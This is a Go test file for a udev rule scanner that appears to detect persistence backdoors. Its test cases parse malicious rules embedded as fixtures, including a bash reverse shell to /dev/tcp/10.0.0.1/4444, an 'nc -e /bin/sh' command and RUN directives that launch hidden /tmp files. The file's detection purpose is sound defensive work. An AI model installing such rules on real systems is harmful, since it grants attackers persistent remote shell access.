/*
©AngelaMos | 2026
udev_test.go

Tests for the udev rule scanner

Tests:
  A rule with several commands is one finding, for the worst of them
  Other operators, types, quotes and continued lines do not hide a command
  The name of a command key inside another value is only text
  /bin/sh by itself counts in RUN, but not in PROGRAM
  The evidence is the whole rule, joined to one line
  All directories are read, and one with two names only once

Connects to:
  udev.go - the code under test
  xdg_test.go - uses tempReference as well
  helpers_test.go - plants the files and compares the findings
*/

package scanner

import "testing"

const tempReference = "temporary directory reference"

func TestUdevScanner_BackdoorRule(t *testing.T) {
	assertFixture(
		t, &UdevScanner{}, "/etc/udev/rules.d/99-usb.rules",
		"udev/backdoor.rules",
		"HIGH Suspicious udev RUN directive: "+
			"download-and-execute chain",
	)
}

func TestUdevScanner_ReadsOnlyRuleFiles(t *testing.T) {
	assertFixture(
		t, &UdevScanner{}, "/etc/udev/rules.d/99-usb.rules.bak",
		"udev/backdoor.rules",
	)
}

func TestUdevScanner_RuleSyntax(t *testing.T) {
	const (
		temp = "MEDIUM Suspicious udev RUN directive: " +
			tempReference
		shell = "MEDIUM Udev rule executes command"
	)

	tests := []struct {
		name string
		rule string
		want []string
	}{
		{
			name: "second command of a rule",
			rule: `RUN+="/bin/true", RUN+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "worst of several commands",
			rule: `RUN+="/tmp/.x", RUN+="nc -e /bin/sh c2 1", ` +
				`RUN+="/bin/sh -c '` + downloadExec + `'"`,
			want: []string{
				"HIGH Suspicious udev RUN directive: " +
					"download-and-execute chain",
			},
		},
		{
			name: "type given in braces",
			rule: `RUN{program}+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "list replaced instead of extended",
			rule: `RUN="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "list replaced for good",
			rule: `RUN:="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "blanks around the operator",
			rule: `RUN += "/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "quotes inside the command",
			rule: `RUN+="/bin/sh -c \"/tmp/.x\""`,
			want: []string{temp},
		},
		{
			name: "backslash before the closing quote",
			rule: `RUN+=e"/bin/true \\", RUN+=e"/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "key and command split by continuations",
			rule: "RU\\\n  N+=\"/tm\\\n# note\n  p/.x\"",
			want: []string{temp},
		},
		{
			name: "rule after a comment that ends in a backslash",
			rule: "# note \\\nRUN+=\"/tmp/.x\"",
			want: []string{temp},
		},
		{
			name: "rule after a continued rule cut off by a blank line",
			rule: "ENV{A}=\"b\\\n\nRUN+=\"/tmp/.x\"",
			want: []string{temp},
		},
		{
			name: "rule after a backslash that is not at the line end",
			rule: "ENV{A}=\"b\\ \nRUN+=\"/tmp/.x\"",
			want: []string{temp},
		},
		{
			name: "rule after a comment that ends in a carriage return",
			rule: "# note\rRUN+=\"/tmp/.x\"",
			want: []string{temp},
		},
		{
			name: "rule after a comment that ends in a null byte",
			rule: "# note\x00RUN+=\"/tmp/.x\"",
			want: []string{temp},
		},
		{
			name: "name of a command key at the end of another value",
			rule: `ACTION=="add", ENV{A}="PROGRAM=", RUN+="/tmp/.backdoor"`,
			want: []string{temp},
		},
		{
			name: "command key with its operator inside another value",
			rule: `ACTION=="add", ENV{A}="x RUN+=", RUN+="/bin/bash ` +
				`-c 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'"`,
			want: []string{
				"CRITICAL Suspicious udev RUN directive: " +
					"reverse shell pattern",
			},
		},
		{
			name: "command key inside the braces of another key",
			rule: `ENV{A RUN+="}="b", RUN+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "command key inside a value that ignores case",
			rule: `ENV{A}==i"PROGRAM=", RUN+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "both prefixes in front of a value",
			rule: `ENV{A}==ie"\"RUN+=", RUN+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "nothing between two keys",
			rule: `ENV{A}="b"RUN+="/tmp/.x"`,
			want: []string{temp},
		},
		{
			name: "program that decides whether the rule matches",
			rule: `PROGRAM=="/tmp/.x"`,
			want: []string{
				"MEDIUM Suspicious udev PROGRAM directive: " +
					tempReference,
			},
		},
		{
			name: "program that supplies properties",
			rule: `IMPORT{program}="/tmp/.x"`,
			want: []string{
				"MEDIUM Suspicious udev IMPORT directive: " +
					tempReference,
			},
		},
		{
			name: "any shell command",
			rule: `RUN+="/bin/sh -c 'echo spidev > %S%p/driver'"`,
			want: []string{shell},
		},
		{
			name: "command without quotes",
			rule: `RUN+=/tmp/.x`,
			want: []string{temp},
		},
		{
			name: "text of a command key that is only a value",
			rule: `ENV{A}="RUN+=/tmp/.x", ENV{B}="x PROGRAM=/tmp/.x"`,
		},
		{
			name: "text of a command key that is only a name",
			rule: `ENV{RUN+="/tmp/.x"}="b"`,
		},
		{
			name: "stock rules",
			rule: `RUN+="/usr/lib/udev/net-helper", ` +
				`RUN{builtin}+="kmod load curl", ` +
				`IMPORT{file}="/tmp/x", SYMLINK+="tmp/x", ` +
				`PROGRAM="/bin/sh -c 'ethtool -i $$1'"`,
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(
				t, tree, "/etc/udev/rules.d/x.rules", tt.rule+"\n",
			)

			assertTitles(
				t, scanTree(t, &UdevScanner{}, tree), tt.want...,
			)
		})
	}
}

func TestUdevScanner_EvidenceIsTheWholeRule(t *testing.T) {
	tree := t.TempDir()
	plantFile(
		t, tree, "/etc/udev/rules.d/x.rules",
		"  ACTION==\"add\", \\\n  RUN+=\"/tmp/.x\"  \n",
	)

	want := `ACTION=="add", RUN+="/tmp/.x"`
	findings := scanTree(t, &UdevScanner{}, tree)
	if len(findings) != 1 || findings[0].Evidence != want {
		t.Errorf("findings = %+v, want one for %q", findings, want)
	}
}

func TestUdevScanner_EveryDirectory(t *testing.T) {
	const (
		rule  = "RUN+=\"/tmp/.x\"\n"
		found = "MEDIUM Suspicious udev RUN directive: " +
			tempReference
	)

	for _, dir := range []string{
		"/etc/udev/rules.d",
		"/run/udev/rules.d",
		"/usr/local/lib/udev/rules.d",
		"/usr/lib/udev/rules.d",
		"/lib/udev/rules.d",
	} {
		t.Run(dir, func(t *testing.T) {
			tree := t.TempDir()
			plantFile(t, tree, dir+"/x.rules", rule)

			assertTitles(t, scanTree(t, &UdevScanner{}, tree), found)
		})
	}

	t.Run("one directory under two names", func(t *testing.T) {
		tree := t.TempDir()
		plantFile(t, tree, "/usr/lib/udev/rules.d/x.rules", rule)
		plantLink(t, tree, "/lib", "usr/lib")

		assertTitles(t, scanTree(t, &UdevScanner{}, tree), found)
	})
}
